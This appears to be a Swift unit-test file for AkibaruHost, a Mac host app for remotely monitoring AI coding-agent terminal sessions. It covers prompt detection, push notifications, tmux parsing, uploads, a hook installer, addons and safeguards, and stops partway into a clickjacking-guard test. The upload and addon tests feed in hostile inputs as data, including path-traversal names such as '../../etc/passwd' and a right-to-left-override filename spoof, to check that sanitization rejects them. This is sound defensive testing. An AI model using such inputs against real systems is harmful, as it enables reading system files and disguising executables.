import XCTest
import CryptoKit
import SharedKit
@testable import AkibaruHost

final class AkibaruHostTests: XCTestCase {

    // MARK: - 1. AgentInbox Prompt / Bell / OSC / Hook Detection

    func testTerminalAnalyzerDetectsApprovalPrompts() {
        let samples = [
            "Do you want to run `rm -rf build`? [y/N]",
            "\u{1B}[33mAllow editing Package.swift?\u{1B}[0m",
            "Approve tool call `run_command` (y/n)",
            "Press Enter to continue"
        ]

        for sample in samples {
            let signal = TerminalOutputAnalyzer.analyze(chunk: Data(sample.utf8))
            guard case .approvalPrompt(let snippet) = signal else {
                XCTFail("Expected .approvalPrompt for '\(sample)', got \(String(describing: signal))")
                continue
            }
            XCTAssertFalse(snippet.isEmpty)
        }
    }

    func testTerminalAnalyzerDetectsStandaloneBell() {
        let chunk = Data("Build finished!\u{07}".utf8)
        let signal = TerminalOutputAnalyzer.analyze(chunk: chunk)
        XCTAssertEqual(signal, .bell(snippet: "Build finished!"))
    }

    func testTerminalAnalyzerDetectsOSC9AndOSC777() {
        let osc9 = Data("\u{1B}]9;Codex finished refactoring\u{07}".utf8)
        XCTAssertEqual(
            TerminalOutputAnalyzer.analyze(chunk: osc9),
            .oscNotification(title: "Terminal Notification", body: "Codex finished refactoring")
        )

        let osc777 = Data("\u{1B}]777;notify;Antigravity;Approval needed for deploy\u{1B}\\".utf8)
        XCTAssertEqual(
            TerminalOutputAnalyzer.analyze(chunk: osc777),
            .oscNotification(title: "Antigravity", body: "Approval needed for deploy")
        )
    }

    func testAgentInboxTransitionsAndUserInputClearsWaiting() {
        let inbox = AgentInboxManager(idleTimeout: 0)
        final class Box: @unchecked Sendable {
            let lock = NSLock()
            var events: [InboxEvent] = []
        }
        let box = Box()
        inbox.onInboxEvent = { event in
            box.lock.lock()
            box.events.append(event)
            box.lock.unlock()
        }

        // Normal output -> running
        XCTAssertNil(inbox.processPTYOutput(sessionName: "codex-1", data: Data("Compiling...\n".utf8)))
        XCTAssertEqual(inbox.state(for: "codex-1")?.status, .running)

        // Approval prompt -> waitingForInput + event emitted
        let event = inbox.processPTYOutput(sessionName: "codex-1", data: Data("Do you want to proceed? [y/N]\n".utf8))
        XCTAssertEqual(event?.status, .waitingForInput)
        XCTAssertEqual(event?.sessionName, "codex-1")
        XCTAssertEqual(inbox.state(for: "codex-1")?.status, .waitingForInput)
        XCTAssertEqual(box.events.count, 1)

        // User sends input -> clears back to running
        inbox.recordUserInput(sessionName: "codex-1")
        XCTAssertEqual(inbox.state(for: "codex-1")?.status, .running)
        XCTAssertNil(inbox.state(for: "codex-1")?.lastPromptSnippet)
    }

    func testAgentInboxIdleAfterActivityTransition() {
        let expectation = XCTestExpectation(description: "Idle-after-activity emits done event")
        let inbox = AgentInboxManager(idleTimeout: 0.15)
        inbox.onInboxEvent = { event in
            if event.sessionName == "agy-1" && event.status == .done {
                expectation.fulfill()
            }
        }

        inbox.processPTYOutput(sessionName: "agy-1", data: Data("Running tests...\n".utf8))
        wait(for: [expectation], timeout: 2.0)
        XCTAssertEqual(inbox.state(for: "agy-1")?.status, .done)
    }

    func testHookHTTPRequestParsingAndInboxHandling() {
        let jsonBody = #"{"sessionName":"agy-main","status":"waitingForInput","title":"Approval","snippet":"Allow git push?"}"#
        let rawHTTP = "POST /hook HTTP/1.1\r\nHost: 127.0.0.1:9848\r\nContent-Type: application/json\r\nContent-Length: \(jsonBody.utf8.count)\r\n\r\n\(jsonBody)"

        let parsed = HookHTTPServer.parseHTTPRequest(Data(rawHTTP.utf8))
        XCTAssertEqual(parsed, .complete(method: "POST", path: "/hook", body: Data(jsonBody.utf8)))

        let payload = try! JSONDecoder().decode(HookEventPayload.self, from: Data(jsonBody.utf8))
        let inbox = AgentInboxManager(idleTimeout: 0)
        let event = inbox.handleHookPayload(payload)
        XCTAssertEqual(event.sessionName, "agy-main")
        XCTAssertEqual(event.status, .waitingForInput)
        XCTAssertEqual(event.title, "Approval")
        XCTAssertEqual(event.snippet, "Allow git push?")
    }

    // MARK: - 2. APNs JWT ES256 Generation & Payload Contract

    func testAPNsJWTGenerationAndSignatureVerification() throws {
        let privateKey = P256.Signing.PrivateKey()
        let pem = privateKey.pemRepresentation
        let generator = try APNsJWTGenerator(p8PEM: pem, keyID: "ABC1234567", teamID: "TEAM987654")

        let fixedDate = Date(timeIntervalSince1970: 1_700_000_000)
        let jwt = try generator.generateToken(issuedAt: fixedDate)
        let parts = jwt.split(separator: ".")
        XCTAssertEqual(parts.count, 3, "JWT must have header.payload.signature")

        // Verify header
        let headerData = try XCTUnwrap(APNsJWTGenerator.base64URLDecode(String(parts[0])))
        let headerJSON = try XCTUnwrap(JSONSerialization.jsonObject(with: headerData) as? [String: String])
        XCTAssertEqual(headerJSON["alg"], "ES256")
        XCTAssertEqual(headerJSON["kid"], "ABC1234567")

        // Verify payload
        let payloadData = try XCTUnwrap(APNsJWTGenerator.base64URLDecode(String(parts[1])))
        let payloadJSON = try XCTUnwrap(JSONSerialization.jsonObject(with: payloadData) as? [String: Any])
        XCTAssertEqual(payloadJSON["iss"] as? String, "TEAM987654")
        XCTAssertEqual(payloadJSON["iat"] as? Int, 1_700_000_000)

        // Verify ES256 raw 64-byte signature cryptographically
        let sigData = try XCTUnwrap(APNsJWTGenerator.base64URLDecode(String(parts[2])))
        XCTAssertEqual(sigData.count, 64)
        let signature = try P256.Signing.ECDSASignature(rawRepresentation: sigData)
        let signingInput = Data("\(parts[0]).\(parts[1])".utf8)
        XCTAssertTrue(privateKey.publicKey.isValidSignature(signature, for: signingInput))
    }

    func testAPNsClientRequestHeadersAndSharedKitPayloadKeys() throws {
        let key = P256.Signing.PrivateKey()
        let config = APNsConfiguration(
            p8PrivateKeyPEM: key.pemRepresentation,
            keyID: "KEY1234567",
            teamID: "TEAM123456",
            bundleID: "com.akibaru.ios",
            useSandboxByDefault: true
        )
        let client = APNsClient(configuration: config, defaultsKey: nil)
        let device = RegisteredDeviceToken(deviceToken: "deadbeef0123456789", isSandbox: true)
        let event = InboxEvent(
            id: "evt-42",
            sessionName: "codex-refactor",
            status: .waitingForInput,
            title: "Approval Needed",
            snippet: "Allow running swift test?"
        )

        let request = try client.buildRequest(for: event, hostName: "MacBookPro", device: device)
        XCTAssertEqual(request.url?.absoluteString, "https://api.sandbox.push.apple.com/3/device/deadbeef0123456789")
        XCTAssertEqual(request.httpMethod, "POST")
        XCTAssertEqual(request.value(forHTTPHeaderField: "apns-topic"), "com.akibaru.ios")
        XCTAssertEqual(request.value(forHTTPHeaderField: "apns-push-type"), "alert")
        XCTAssertTrue(request.value(forHTTPHeaderField: "authorization")?.hasPrefix("bearer ") == true)

        let bodyData = try XCTUnwrap(request.httpBody)
        let json = try XCTUnwrap(JSONSerialization.jsonObject(with: bodyData) as? [AnyHashable: Any])
        XCTAssertEqual(APNsPayloadKeys.extractSessionName(from: json), "codex-refactor")
        XCTAssertEqual(APNsPayloadKeys.extractEventType(from: json), .waitingForInput)
        XCTAssertEqual(json[APNsPayloadKeys.eventId] as? String, "evt-42")
        XCTAssertEqual(json[APNsPayloadKeys.hostName] as? String, "MacBookPro")
        XCTAssertEqual(json[APNsPayloadKeys.snippet] as? String, "Allow running swift test?")
    }

    // MARK: - 3. Tmux Output Parsing & Presets

    func testTmuxListSessionsParsing() {
        // Ensure formatDelimiter contains only printable ASCII (never control chars like \t that tmux converts to _ in C locale).
        XCTAssertTrue(TmuxManager.formatDelimiter.unicodeScalars.allSatisfy { $0.value >= 0x20 && $0.value < 0x7F })

        let d = TmuxManager.formatDelimiter
        let sampleOutput = """
        codex-api\(d)/Users/dev/my project-api\(d)codex\(d)1700000100\(d)120\(d)40
        agy-web\(d)/Users/dev/web_app\(d)agy\(d)1700000200\(d)100\(d)32
        dev-shell\(d)/Users/dev\(d)zsh\(d)1700000300\(d)80\(d)24
        """

        let sessions = TmuxManager.parseListSessionsOutput(sampleOutput)
        XCTAssertEqual(sessions.count, 3)

        XCTAssertEqual(sessions[0].name, "codex-api")
        XCTAssertEqual(sessions[0].preset, .codex)
        XCTAssertEqual(sessions[0].workingDirectory, "/Users/dev/my project-api")
        XCTAssertEqual(sessions[0].cols, 120)
        XCTAssertEqual(sessions[0].rows, 40)

        XCTAssertEqual(sessions[1].name, "agy-web")
        XCTAssertEqual(sessions[1].preset, .antigravity)
        XCTAssertEqual(sessions[1].workingDirectory, "/Users/dev/web_app")
        XCTAssertEqual(sessions[1].cols, 100)
        XCTAssertEqual(sessions[1].rows, 32)

        XCTAssertEqual(sessions[2].name, "dev-shell")
        XCTAssertEqual(sessions[2].preset, .shell)
        XCTAssertEqual(sessions[2].workingDirectory, "/Users/dev")
    }

    func testTmuxSessionNameSanitization() {
        XCTAssertEqual(TmuxManager.sanitizeSessionName("my:project.1 "), "my-project-1")
        XCTAssertNil(TmuxManager.sanitizeSessionName("   "))
    }

    func testTmuxCapturePaneArgumentsClamping() {
        XCTAssertEqual(
            TmuxManager.capturePaneArguments(sessionName: "codex-1", lines: 2000),
            ["capture-pane", "-t", "codex-1", "-p", "-J", "-S", "-2000"]
        )
        // Below lower bound clamps to 100
        XCTAssertEqual(
            TmuxManager.capturePaneArguments(sessionName: "codex-1", lines: 10),
            ["capture-pane", "-t", "codex-1", "-p", "-J", "-S", "-100"]
        )
        // Above upper bound clamps to 10000
        XCTAssertEqual(
            TmuxManager.capturePaneArguments(sessionName: "codex-1", lines: 99_999),
            ["capture-pane", "-t", "codex-1", "-p", "-J", "-S", "-10000"]
        )
    }

    // MARK: - 4. Auth Token Validation, Tailscale IP Detection & QR Generation

    func testTokenStoreValidationAndRotation() {
        let store = TokenStore(backend: .memory)
        let token1 = store.loadOrCreateToken()
        XCTAssertGreaterThanOrEqual(token1.count, 32)
        XCTAssertEqual(store.loadOrCreateToken(), token1)

        XCTAssertTrue(store.validate(token: token1))
        XCTAssertFalse(store.validate(token: "wrong-token"))
        XCTAssertFalse(store.validate(token: ""))

        let token2 = store.rotateToken()
        XCTAssertNotEqual(token1, token2)
        XCTAssertFalse(store.validate(token: token1))
        XCTAssertTrue(store.validate(token: token2))
    }

    func testTailscaleIPv4DetectionAndQRCodeGeneration() {
        XCTAssertTrue(NetworkInterfaceDetector.isTailscaleIPv4("100.64.0.1"))
        XCTAssertTrue(NetworkInterfaceDetector.isTailscaleIPv4("100.101.202.55"))
        XCTAssertTrue(NetworkInterfaceDetector.isTailscaleIPv4("100.127.255.254"))
        XCTAssertFalse(NetworkInterfaceDetector.isTailscaleIPv4("192.168.1.42"))
        XCTAssertFalse(NetworkInterfaceDetector.isTailscaleIPv4("100.63.0.1"))
        XCTAssertFalse(NetworkInterfaceDetector.isTailscaleIPv4("100.128.0.1"))

        let payload = PairingPayload(host: "100.88.12.34", port: 9847, token: "abc123token", hostName: "StudioMac")
        let urlString = payload.pairingURL?.absoluteString ?? ""
        XCTAssertTrue(urlString.hasPrefix("akibaru://pair?"))
        XCTAssertNotNil(QRCodeGenerator.generateCGImage(from: urlString))
    }

    // MARK: - 5. Structured Logging, APNs Silence, Diagnostics Endpoints & Screen/Input Helpers

    func testAkibaruLoggerRingBufferAndJSONLOutput() throws {
        let tempDir = FileManager.default.temporaryDirectory.appendingPathComponent("akibaru-log-test-\(UUID().uuidString)")
        let logFile = tempDir.appendingPathComponent("machost.jsonl")
        defer { try? FileManager.default.removeItem(at: tempDir) }

        let logger = AkibaruLogger(logFileURL: logFile, maxEntries: 3)
        logger.debug(.server, "msg1")
        logger.info(.auth, "msg2", metadata: ["client": "abc"])
        logger.warning(.apns, "msg3")
        logger.error(.screen, "msg4")
        logger.flush()

        // Ring buffer capped at maxEntries = 3 (msg1 evicted)
        let recent = logger.recentEntries(limit: 10)
        XCTAssertEqual(recent.map(\.message), ["msg2", "msg3", "msg4"])

        // minLevel filter
        let warningsAndAbove = logger.recentEntries(limit: 10, minLevel: .warning)
        XCTAssertEqual(warningsAndAbove.map(\.message), ["msg3", "msg4"])

        // JSONL file contains all 4 valid JSON lines
        let contents = try String(contentsOf: logFile, encoding: .utf8)
        let lines = contents.split(separator: "\n")
        XCTAssertEqual(lines.count, 4)

        let decoder = JSONDecoder()
        decoder.dateDecodingStrategy = .iso8601
        let decodedLast = try decoder.decode(LogEntry.self, from: Data(lines[3].utf8))
        XCTAssertEqual(decodedLast.level, .error)
        XCTAssertEqual(decodedLast.category, .screen)
        XCTAssertEqual(decodedLast.message, "msg4")
    }

    func testAPNsUnconfiguredSilentlySkipsWithoutSpam() async {
        let testLogger = AkibaruLogger(logFileURL: nil, maxEntries: 50)
        let client = APNsClient(configuration: APNsConfiguration(), defaultsKey: nil, logger: testLogger)
        client.registerDevice(token: "abcdef1234567890", isSandbox: true)

        let event = InboxEvent(
            sessionName: "codex-1",
            status: .waitingForInput,
            title: "Approval Needed",
            snippet: "Allow?"
        )

        // Should skip silently with zero log spam when APNs is unconfigured
        await client.notifyAllDevices(for: event, hostName: "TestMac")
        XCTAssertTrue(testLogger.recentEntries(limit: 50).isEmpty)
        XCTAssertEqual(client.lastPushResult, "none")

        // Startup status logs exactly once at .info
        client.logStartupStatus()
        let entries = testLogger.recentEntries(limit: 50)
        XCTAssertEqual(entries.count, 1)
        XCTAssertEqual(entries[0].level, .info)
        XCTAssertEqual(entries[0].category, .apns)
    }

    func testAgentInboxDeduplicatesIdenticalTransitions() {
        let inbox = AgentInboxManager(idleTimeout: 0, dedupeWindow: 5.0, logger: AkibaruLogger(logFileURL: nil))
        final class Counter: @unchecked Sendable {
            let lock = NSLock()
            var count = 0
        }
        let counter = Counter()
        inbox.onInboxEvent = { _ in
            counter.lock.lock()
            counter.count += 1
            counter.lock.unlock()
        }

        let t0 = Date(timeIntervalSince1970: 1_700_000_000)
        inbox.processPTYOutput(sessionName: "codex-1", data: Data("Do you want to proceed? [y/N]\n".utf8), now: t0)
        inbox.processPTYOutput(sessionName: "codex-1", data: Data("Do you want to proceed? [y/N]\n".utf8), now: t0.addingTimeInterval(1.0))
        XCTAssertEqual(counter.count, 1, "Identical transition within dedupeWindow must be suppressed")

        // After dedupeWindow expires, a new event can fire
        inbox.processPTYOutput(sessionName: "codex-1", data: Data("Do you want to proceed? [y/N]\n".utf8), now: t0.addingTimeInterval(6.0))
        XCTAssertEqual(counter.count, 2)
    }

    func testHookHTTPServerHealthMetricsAndLogsEndpoints() throws {
        let testLogger = AkibaruLogger(logFileURL: nil, maxEntries: 50)
        testLogger.info(.server, "booted")
        testLogger.warning(.auth, "bad token")
        testLogger.error(.screen, "capture err")

        let provider = HookDiagnosticsProvider(
            health: {
                HealthResponse(
                    status: "ok",
                    uptimeSeconds: 42,
                    wsPort: 9847,
                    connectedClients: 1,
                    activeSessions: 2,
                    apnsConfigured: false,
                    screenStreaming: true,
                    screenRecordingGranted: true,
                    accessibilityGranted: false
                )
            },
            metrics: {
                MetricsResponse(
                    uptimeSeconds: 42,
                    connectedClients: 1,
                    activeSessions: 2,
                    totalEventsEmitted: 7,
                    sessionStates: ["codex-1": "running"],
                    lastAPNsResult: "none",
                    screenStream: ScreenStreamStats(isStreaming: true, fps: 29.5, framesSent: 120, droppedFrames: 1, bitrateKbps: 2400)
                )
            }
        )

        let server = HookHTTPServer(port: 9848, diagnostics: provider, logger: testLogger) { _ in }
        let decoder = JSONDecoder()
        decoder.dateDecodingStrategy = .iso8601

        let healthResp = server.routeRequest(method: "GET", path: "/health", body: Data())
        XCTAssertEqual(healthResp.status, "200 OK")
        let health = try decoder.decode(HealthResponse.self, from: healthResp.body)
        XCTAssertEqual(health.status, "ok")
        XCTAssertEqual(health.wsPort, 9847)
        XCTAssertEqual(health.connectedClients, 1)
        XCTAssertTrue(health.screenStreaming)
        XCTAssertFalse(health.apnsConfigured)

        let metricsResp = server.routeRequest(method: "GET", path: "/metrics", body: Data())
        XCTAssertEqual(metricsResp.status, "200 OK")
        let metrics = try decoder.decode(MetricsResponse.self, from: metricsResp.body)
        XCTAssertEqual(metrics.totalEventsEmitted, 7)
        XCTAssertEqual(metrics.screenStream.framesSent, 120)
        XCTAssertEqual(metrics.screenStream.bitrateKbps, 2400)

        let logsResp = server.routeRequest(method: "GET", path: "/logs?limit=2&level=warning", body: Data())
        XCTAssertEqual(logsResp.status, "200 OK")
        let logs = try decoder.decode(LogsResponse.self, from: logsResp.body)
        XCTAssertEqual(logs.count, 2)
        XCTAssertEqual(logs.entries.map(\.level), [.warning, .error])
    }

    func testRemoteInputInjectorCoordinateClampingAndScaledDimensions() {
        let bounds = CGRect(x: 100, y: 50, width: 1440, height: 900)

        // Relative move within bounds
        let p1 = RemoteInputInjector.clampedRelativePoint(current: CGPoint(x: 500, y: 300), dx: 25, dy: -40, bounds: bounds)
        XCTAssertEqual(p1, CGPoint(x: 525, y: 260))

        // Relative move exceeding lower-left and upper-right bounds clamps cleanly
        let pMin = RemoteInputInjector.clampedRelativePoint(current: CGPoint(x: 110, y: 60), dx: -500, dy: -500, bounds: bounds)
        XCTAssertEqual(pMin, CGPoint(x: 100, y: 50))

        let pMax = RemoteInputInjector.clampedRelativePoint(current: CGPoint(x: 1500, y: 900), dx: 500, dy: 500, bounds: bounds)
        XCTAssertEqual(pMax, CGPoint(x: 1539, y: 949))

        // Absolute normalized coordinates clamp to [0, 1]
        let absMid = RemoteInputInjector.absolutePoint(nx: 0.5, ny: 0.5, bounds: bounds)
        XCTAssertEqual(absMid, CGPoint(x: 820, y: 500))

        let absOut = RemoteInputInjector.absolutePoint(nx: 1.5, ny: -0.2, bounds: bounds)
        XCTAssertEqual(absOut, CGPoint(x: 1539, y: 50))

        // Modifier flag mapping
        let flags = RemoteInputInjector.cgEventFlags(for: [.command, .shift])
        XCTAssertTrue(flags.contains(.maskCommand))
        XCTAssertTrue(flags.contains(.maskShift))
        XCTAssertFalse(flags.contains(.maskControl))

        // H.264 even dimension scaling
        let scaled = ScreenStreamEngine.scaledDimensions(sourceWidth: 2560, sourceHeight: 1600, maxWidth: 1280)
        XCTAssertEqual(scaled.width, 1280)
        XCTAssertEqual(scaled.height, 800)
        XCTAssertEqual(scaled.width % 2, 0)
        XCTAssertEqual(scaled.height % 2, 0)
    }

    // MARK: - 6. Phase 3: File Uploads, Actionable APNs Category & HookInstaller

    func testFileUploadManagerSanitizationSavingPruningAndShellEscaping() throws {
        // Sanitization strips path traversal, BiDi controls, and leading dots
        XCTAssertEqual(FileUploadManager.sanitizeFileName("../../etc/passwd"), "passwd")
        XCTAssertEqual(FileUploadManager.sanitizeFileName("..hidden\u{202E}gnp.exe"), "hiddengnp.exe")
        XCTAssertEqual(FileUploadManager.sanitizeFileName("my screenshot 1.png"), "my_screenshot_1.png")
        XCTAssertEqual(FileUploadManager.sanitizeFileName("..."), "upload.bin")

        // POSIX single-quote shell escaping with trailing space
        XCTAssertEqual(
            FileUploadManager.shellEscapePath("/tmp/akibaru-uploads/123_bob's shot.png"),
            "'/tmp/akibaru-uploads/123_bob'\\''s shot.png' "
        )

        // Save + size limit + 24h pruning in isolated temp directory
        let tempDir = FileManager.default.temporaryDirectory.appendingPathComponent("akibaru-uploads-test-\(UUID().uuidString)")
        defer { try? FileManager.default.removeItem(at: tempDir) }

        let manager = FileUploadManager(
            uploadsDirectory: tempDir,
            maxFileSizeBytes: 1024,
            retentionSeconds: 3600,
            logger: AkibaruLogger(logFileURL: nil)
        )

        let payload = Data("hello screenshot".utf8)
        let saved = try manager.saveUpload(fileName: "../nested/shot.png", data: payload, now: Date(timeIntervalSince1970: 1_700_000_000))
        XCTAssertTrue(saved.path.hasPrefix(tempDir.standardizedFileURL.path + "/"))
        XCTAssertTrue(saved.lastPathComponent.hasSuffix("_shot.png"))
        XCTAssertEqual(try Data(contentsOf: saved), payload)

        // Rejects oversized uploads
        let oversized = Data(repeating: 0x41, count: 2048)
        XCTAssertThrowsError(try manager.saveUpload(fileName: "big.bin", data: oversized))

        // Prunes files older than retention window
        let staleDate = Date(timeIntervalSince1970: 1_700_000_000 - 7200)
        try FileManager.default.setAttributes([.modificationDate: staleDate], ofItemAtPath: saved.path)
        manager.pruneExpiredFiles(now: Date(timeIntervalSince1970: 1_700_000_000))
        XCTAssertFalse(FileManager.default.fileExists(atPath: saved.path))
    }

    func testAPNsPayloadIncludesActionableCategoryForWaitingForInput() throws {
        let waitingEvent = InboxEvent(
            id: "evt-wait",
            sessionName: "codex-1",
            status: .waitingForInput,
            title: "Approval Needed",
            snippet: "Allow running swift test?"
        )
        let waitingData = try APNsClient.buildPayload(for: waitingEvent, hostName: "StudioMac")
        let waitingJSON = try XCTUnwrap(JSONSerialization.jsonObject(with: waitingData) as? [String: Any])
        let waitingAPS = try XCTUnwrap(waitingJSON["aps"] as? [String: Any])
        XCTAssertEqual(waitingAPS["category"] as? String, APNsNotificationCategory.agentPrompt)

        let doneEvent = InboxEvent(
            id: "evt-done",
            sessionName: "codex-1",
            status: .done,
            title: "Done",
            snippet: "All tests passed"
        )
        let doneData = try APNsClient.buildPayload(for: doneEvent, hostName: "StudioMac")
        let doneJSON = try XCTUnwrap(JSONSerialization.jsonObject(with: doneData) as? [String: Any])
        let doneAPS = try XCTUnwrap(doneJSON["aps"] as? [String: Any])
        XCTAssertNil(doneAPS["category"])
    }

    func testHookInstallerCodexAndAntigravityPatchingAndUninstall() throws {
        let tempRoot = FileManager.default.temporaryDirectory.appendingPathComponent("akibaru-hooks-test-\(UUID().uuidString)")
        defer { try? FileManager.default.removeItem(at: tempRoot) }

        let notifyURL = tempRoot.appendingPathComponent("bin/akibaru-notify")
        let codexURL = tempRoot.appendingPathComponent("codex/config.toml")
        let agyURL = tempRoot.appendingPathComponent("antigravity/hooks.json")

        // Seed existing Codex config with a [section] table
        try FileManager.default.createDirectory(at: codexURL.deletingLastPathComponent(), withIntermediateDirectories: true)
        try "model = \"o3\"\n[mcp_servers]\nfoo = \"bar\"\n".write(to: codexURL, atomically: true, encoding: .utf8)

        let installer = HookInstaller(
            notifyScriptURL: notifyURL,
            codexConfigURL: codexURL,
            antigravityHooksURL: agyURL,
            logger: AkibaruLogger(logFileURL: nil)
        )

        try installer.installCodexHook()
        XCTAssertTrue(installer.isNotifyScriptInstalled)
        XCTAssertTrue(installer.isCodexHookInstalled)
        XCTAssertTrue(FileManager.default.fileExists(atPath: codexURL.appendingPathExtension("akibaru.bak").path))

        let codexText = try String(contentsOf: codexURL, encoding: .utf8)
        let notifyRange = try XCTUnwrap(codexText.range(of: "notify ="))
        let sectionRange = try XCTUnwrap(codexText.range(of: "[mcp_servers]"))
        XCTAssertLessThan(notifyRange.lowerBound, sectionRange.lowerBound, "notify key must stay top-level before [mcp_servers]")

        try installer.uninstallCodexHook()
        XCTAssertFalse(installer.isCodexHookInstalled)

        // Seed existing Antigravity hooks.json
        try FileManager.default.createDirectory(at: agyURL.deletingLastPathComponent(), withIntermediateDirectories: true)
        try "{\"existing\": true}".write(to: agyURL, atomically: true, encoding: .utf8)

        try installer.installAntigravityHook()
        XCTAssertTrue(installer.isAntigravityHookInstalled)
        XCTAssertTrue(FileManager.default.fileExists(atPath: agyURL.appendingPathExtension("akibaru.bak").path))

        let agyData = try Data(contentsOf: agyURL)
        let agyJSON = try XCTUnwrap(JSONSerialization.jsonObject(with: agyData) as? [String: Any])
        XCTAssertEqual(agyJSON["existing"] as? Bool, true)
        XCTAssertNotNil(agyJSON["akibaru"])

        try installer.uninstallAntigravityHook()
        XCTAssertFalse(installer.isAntigravityHookInstalled)
    }

    // MARK: - 7. Phase 4: Mini-Loom AddonStore & /api/addons HTTP Endpoints

    func testAddonStoreUpsertVersioningUndoRemoveSanitizationAndLimits() throws {
        let tempRoot = FileManager.default.temporaryDirectory.appendingPathComponent("akibaru-addons-test-\(UUID().uuidString)")
        defer { try? FileManager.default.removeItem(at: tempRoot) }

        let store = AddonStore(rootDirectory: tempRoot, logger: AkibaruLogger(logFileURL: nil))

        // ID sanitization rejects path traversal and invalid chars
        XCTAssertThrowsError(try AddonStore.sanitizeAddonId("../evil"))
        XCTAssertThrowsError(try AddonStore.sanitizeAddonId("bad/id"))
        XCTAssertThrowsError(try AddonStore.sanitizeAddonId("bad id with spaces"))
        XCTAssertEqual(try AddonStore.sanitizeAddonId("build-monitor_v1.0"), "build-monitor_v1.0")

        // Rejects AST exceeding 128 nodes
        let tooManyChildren = (0..<130).map { LoomNode.text(value: "item-\($0)", style: nil, color: nil, monospaced: nil) }
        let oversizedAST = LoomAddon(id: "too-big", title: "Too Big", root: .vstack(spacing: 4, children: tooManyChildren))
        XCTAssertThrowsError(try store.upsert(oversizedAST))

        // Upsert v1
        let v1 = LoomAddon(
            id: "demo-widget",
            title: "Build Status v1",
            root: .vstack(spacing: 8, children: [
                .text(value: "v1", style: .body, color: .primary, monospaced: nil),
                .toggle(id: "auto", label: "Auto", isOn: false, action: .callback(event: "toggle", payload: nil))
            ])
        )
        let saved1 = try store.upsert(v1)
        XCTAssertEqual(saved1.version, 1)
        XCTAssertFalse(saved1.canUndo)

        // Toggle update modifies in-place without bumping version
        let toggled = store.applyToggleUpdate(addonId: "demo-widget", actionId: "auto", isOn: true)
        XCTAssertEqual(toggled?.version, 1)
        if case .vstack(_, let children) = toggled?.root,
           case .toggle(_, _, let isOn, _) = children[1] {
            XCTAssertTrue(isOn)
        } else {
            XCTFail("Expected toggled node")
        }

        // Upsert v2 -> archives v1, enables undo
        let v2 = LoomAddon(
            id: "demo-widget",
            title: "Build Status v2",
            root: .text(value: "v2", style: .headline, color: .green, monospaced: nil)
        )
        let saved2 = try store.upsert(v2)
        XCTAssertEqual(saved2.version, 2)
        XCTAssertTrue(saved2.canUndo)

        // Undo restores v1
        let restored = try store.undo(addonId: "demo-widget")
        XCTAssertEqual(restored?.version, 1)
        XCTAssertEqual(restored?.title, "Build Status v1")
        XCTAssertEqual(restored?.canUndo, false)

        // Callback event persistence
        let cbEvent = LoomAddonCallbackEvent(addonId: "demo-widget", actionId: "auto", event: "toggle", payload: ["k": "v"], toggleValue: true, timestamp: Date())
        store.recordCallbackEvent(cbEvent)
        let events = store.recentEvents(addonId: "demo-widget")
        XCTAssertEqual(events.count, 1)
        XCTAssertEqual(events[0].event, "toggle")
        XCTAssertEqual(events[0].toggleValue, true)

        // Remove cleans up active addon
        XCTAssertTrue(try store.remove(addonId: "demo-widget"))
        XCTAssertNil(store.addon(id: "demo-widget"))
    }

    func testHookHTTPServerAddonEndpoints() throws {
        let tempRoot = FileManager.default.temporaryDirectory.appendingPathComponent("akibaru-http-addons-\(UUID().uuidString)")
        defer { try? FileManager.default.removeItem(at: tempRoot) }

        let store = AddonStore(rootDirectory: tempRoot, logger: AkibaruLogger(logFileURL: nil))
        let api = HookControlAPI(
            listSessions: { [] },
            createSession: { name, preset, dir in TmuxSession(name: name ?? "s1", preset: preset, workingDirectory: dir ?? "") },
            sendToSession: { _, _, _ in },
            killSession: { _ in },
            listAddons: { store.listAddons() },
            upsertAddon: { incoming, bytes in try store.upsert(incoming, rawByteCount: bytes) },
            undoAddon: { id in try store.undo(addonId: id) },
            removeAddon: { id in try store.remove(addonId: id) },
            addonEvents: { id in store.recentEvents(addonId: id) }
        )

        let server = HookHTTPServer(port: 9848, controlAPI: api, logger: AkibaruLogger(logFileURL: nil)) { _ in }
        let demo = AddonStore.makeDemoAddon(sessionName: "codex-1")
        let body = try ProtocolCodec.makeEncoder().encode(demo)

        // POST /api/addons
        let postResp = server.routeRequest(method: "POST", path: "/api/addons", body: body)
        XCTAssertEqual(postResp.status, "200 OK")
        let decoded = try ProtocolCodec.makeDecoder().decode(LoomAddon.self, from: postResp.body)
        XCTAssertEqual(decoded.id, demo.id)
        XCTAssertEqual(decoded.version, 1)

        // GET /api/addons
        let listResp = server.routeRequest(method: "GET", path: "/api/addons", body: Data())
        XCTAssertEqual(listResp.status, "200 OK")
        let list = try ProtocolCodec.makeDecoder().decode([LoomAddon].self, from: listResp.body)
        XCTAssertEqual(list.count, 1)

        // POST /api/addons/remove
        let removeResp = server.routeRequest(method: "POST", path: "/api/addons/remove", body: Data("{\"addonId\":\"\(demo.id)\"}".utf8))
        XCTAssertEqual(removeResp.status, "200 OK")
        XCTAssertTrue(store.listAddons().isEmpty)
    }

    // MARK: - Safeguards & Demo #1 Clickjacking Guard

    func testSafeguardStoreEnvParsingPatchingAndIncidentCap() {
        let storeOff = SafeguardStore(environment: ["AKIBARU_SAFEGUARDS": "off"], logger: AkibaruLogger(logFileURL: nil))
        XCTAssertEqual(storeOff.config, .allOff)

        let storeOverride = SafeguardStore(
            environment: ["AKIBARU_SAFEGUARDS": "off", "AKIBARU_GUARD_CLICKJACKING": "on"],
            logger: AkibaruLogger(logFileURL: nil)
        )
        XCTAssertTrue(storeOverride.config.loomClickjackingGuard)
        XCTAssertFalse(storeOverride.config.terminalLinkGuard)

        let store = SafeguardStore(initialConfig: .allOn, logger: AkibaruLogger(logFileURL: nil))
        let patched = store.applyPatch(SafeguardConfigPatch(loomClickjackingGuard: false))
        XCTAssertFalse(patched.loomClickjackingGuard)
        XCTAssertTrue(patched.terminalLinkGuard)

        let allOff = store.applyPatch(SafeguardConfigPatch(all: false))
        XCTAssertEqual(allOff, .allOff)

        for i in 0..<60 {
            store.recordIncident(SafeguardIncident(
                id: "inc-\(i)",
                ruleId: LoomClickjackingGuard.ruleId,
                title: "Blocked \(i)",
                attemptedSummary: "Summary \(i)",
                attemptedPayload: "payload \(i)",
                howUserGetsHacked: "hack",
                whyItHappens: "why",
                howSafeguardStoppedIt: "stopped"
            ))
        }
        let listed = store.listIncidents()
        XCTAssertEqual(listed.count, SafeguardStore.maxIncidents)
        XCTAssertEqual(listed.first?.id, "inc-59")

        store.clearIncidents()
        XCTAssertTrue(store.listIncidents().isEmpty)
    }

    func testLoomClickjackingGuardBlocksMaliciousWidgetsAndAllowsCleanWidget() throws {
